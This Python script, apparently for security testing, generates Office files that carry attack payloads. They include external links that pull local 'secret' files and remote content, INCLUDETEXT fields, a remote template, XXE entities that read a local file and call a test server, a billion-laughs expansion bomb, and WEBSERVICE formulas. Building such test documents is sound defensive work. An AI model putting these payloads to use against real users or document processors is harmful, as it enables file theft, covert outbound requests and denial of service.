"""產生含外部參照的惡意 Office 文件（資安測試用）：連結圖片、INCLUDE 欄位、外部範本、XXE、WEBSERVICE 公式。

base：本機 HTTP 測試伺服器網址；secret_txt / secret_png：模擬使用者電腦中不應被讀取或嵌入的檔案。
"""
from __future__ import annotations

import re
import zipfile
from pathlib import Path

import docx
import openpyxl
import pptx

R_NS = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
IMG_REL = R_NS + "/image"


def rewrite_zip(src: Path, dst: Path, changes: dict) -> Path:
    """changes：{壓縮檔內路徑: 函式(原內容字串或 None) -> 新內容}；其餘項目原封不動複製。"""
    with zipfile.ZipFile(src) as zin, zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zout:
        names = zin.namelist()
        for n in names:
            data = zin.read(n)
            if n in changes:
                data = changes[n](data.decode("utf-8")).encode("utf-8")
            zout.writestr(n, data)
        for n, fn in changes.items():
            if n not in names:
                zout.writestr(n, fn(None).encode("utf-8"))
    return dst


def _add_rels(xml: str, rels: str) -> str:
    return xml.replace("</Relationships>", rels + "</Relationships>")


def _ext_rel(rid: str, target: str, rel_type: str = IMG_REL) -> str:
    return f'<Relationship Id="{rid}" Type="{rel_type}" Target="{target}" TargetMode="External"/>'


def _base_docx(root: Path, name: str) -> Path:
    d = docx.Document()
    d.add_paragraph("一般內容 normal content")
    path = root / f"_base_{name}.docx"
    d.save(path)
    return path


def _docx_linked_pic(rid: str, n: int) -> str:
    return (
        f'<w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing">'
        f'<wp:extent cx="900000" cy="900000"/><wp:docPr id="{n}" name="P{n}"/>'
        f'<a:graphic xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">'
        f'<a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture">'
        f'<pic:pic xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"><pic:nvPicPr>'
        f'<pic:cNvPr id="{n}" name="P{n}"/><pic:cNvPicPr/></pic:nvPicPr>'
        f'<pic:blipFill><a:blip xmlns:r="{R_NS}" r:link="{rid}"/><a:stretch><a:fillRect/></a:stretch></pic:blipFill>'
        f'<pic:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="900000" cy="900000"/></a:xfrm>'
        f'<a:prstGeom prst="rect"><a:avLst/></a:prstGeom></pic:spPr></pic:pic></a:graphicData></a:graphic>'
        f'</wp:inline></w:drawing></w:r></w:p>')


def docx_linked_images(root: Path, base: str, secret_png: Path) -> Path:
    return rewrite_zip(_base_docx(root, "linked"), root / "linked_images.docx", {
        "word/document.xml": lambda x: x.replace(
            "<w:sectPr", _docx_linked_pic("rIdX1", 101) + _docx_linked_pic("rIdX2", 102) + "<w:sectPr", 1),
        "word/_rels/document.xml.rels": lambda x: _add_rels(
            x, _ext_rel("rIdX1", f"{base}/linked.png") + _ext_rel("rIdX2", secret_png.as_uri())),
    })


def docx_include_fields(root: Path, base: str, secret_txt: Path) -> Path:
    local = str(secret_txt).replace("\\", "\\\\")
    fields = (f'<w:p><w:fldSimple w:instr=\' INCLUDEPICTURE "{base}/field.png" \\d \'><w:r><w:t>圖片欄位</w:t></w:r></w:fldSimple></w:p>'
              f'<w:p><w:fldSimple w:instr=\' INCLUDETEXT "{local}" \'><w:r><w:t>本機文字欄位</w:t></w:r></w:fldSimple></w:p>'
              f'<w:p><w:fldSimple w:instr=\' INCLUDETEXT "{base}/inc.txt" \'><w:r><w:t>網路文字欄位</w:t></w:r></w:fldSimple></w:p>')
    return rewrite_zip(_base_docx(root, "fields"), root / "fields.docx", {
        "word/document.xml": lambda x: x.replace("<w:sectPr", fields + "<w:sectPr", 1)})


def docx_remote_template(root: Path, base: str) -> Path:
    rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            + _ext_rel("rIdT", f"{base}/template.dotx", R_NS + "/attachedTemplate") + "</Relationships>")
    return rewrite_zip(_base_docx(root, "template"), root / "template.docx", {
        "word/settings.xml": lambda x: x.replace("<w:zoom", f'<w:attachedTemplate xmlns:r="{R_NS}" r:id="rIdT"/><w:zoom', 1),
        "word/_rels/settings.xml.rels": lambda x: rels,
    })


def _with_doctype(xml: str, root_name: str, entities: str) -> str:
    return re.sub(r"^(<\?xml[^>]*\?>)?", lambda m: (m.group(1) or "") + f"<!DOCTYPE {root_name} [{entities}]>", xml, 1)


def docx_xxe(root: Path, base: str, secret_txt: Path) -> Path:
    ents = f'<!ENTITY xxe SYSTEM "{secret_txt.as_uri()}"><!ENTITY net SYSTEM "{base}/xxe">'
    return rewrite_zip(_base_docx(root, "xxe"), root / "xxe.docx", {
        "word/document.xml": lambda x: _with_doctype(x, "w:document", ents)
        .replace("一般內容 normal content", "一般內容 &xxe; &net;")})


def docx_billion_laughs(root: Path) -> Path:
    ents = '<!ENTITY a0 "lol">' + "".join(f'<!ENTITY a{i} "{("&a" + str(i - 1) + ";") * 10}">' for i in range(1, 10))
    return rewrite_zip(_base_docx(root, "laughs"), root / "laughs.docx", {
        "word/document.xml": lambda x: _with_doctype(x, "w:document", ents)
        .replace("一般內容 normal content", "&a9;")})


def xlsx_webservice(root: Path, base: str) -> Path:
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"] = "一般"
    ws["B1"] = f'=WEBSERVICE("{base}/ws")'
    ws["C1"] = f'=FILTERXML(WEBSERVICE("{base}/ws2"),"//a")'
    path = root / "webservice.xlsx"
    wb.save(path)
    return path


def xlsx_xxe(root: Path, secret_txt: Path) -> Path:
    wb = openpyxl.Workbook()
    wb.active["A1"] = "PLACEHOLDER"
    tmp = root / "_base_xxe.xlsx"
    wb.save(tmp)
    with zipfile.ZipFile(tmp) as z:
        part = "xl/sharedStrings.xml" if "xl/sharedStrings.xml" in z.namelist() else "xl/worksheets/sheet1.xml"
    ents = f'<!ENTITY xxe SYSTEM "{secret_txt.as_uri()}">'
    return rewrite_zip(tmp, root / "xxe.xlsx", {
        part: lambda x: _with_doctype(x, "x", ents).replace("PLACEHOLDER", "&xxe;")})


def pptx_linked_images(root: Path, base: str, secret_png: Path) -> Path:
    prs = pptx.Presentation()
    prs.slides.add_slide(prs.slide_layouts[5]).shapes.title.text = "簡報"
    tmp = root / "_base_linked.pptx"
    prs.save(tmp)
    pic = ('<p:pic xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
           'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">'
           '<p:nvPicPr><p:cNvPr id="{n}" name="L{n}"/><p:cNvPicPr/><p:nvPr/></p:nvPicPr>'
           f'<p:blipFill><a:blip xmlns:r="{R_NS}" r:link="{{rid}}"/><a:stretch><a:fillRect/></a:stretch></p:blipFill>'
           '<p:spPr><a:xfrm><a:off x="{x}" y="1000000"/><a:ext cx="1000000" cy="1000000"/></a:xfrm>'
           '<a:prstGeom prst="rect"><a:avLst/></a:prstGeom></p:spPr></p:pic>')
    return rewrite_zip(tmp, root / "linked.pptx", {
        "ppt/slides/slide1.xml": lambda x: x.replace(
            "</p:spTree>", pic.format(n=50, rid="rIdL1", x=1000000) + pic.format(n=51, rid="rIdL2", x=3000000)
            + "</p:spTree>"),
        "ppt/slides/_rels/slide1.xml.rels": lambda x: _add_rels(
            x, _ext_rel("rIdL1", f"{base}/plinked.png") + _ext_rel("rIdL2", secret_png.as_uri())),
    })
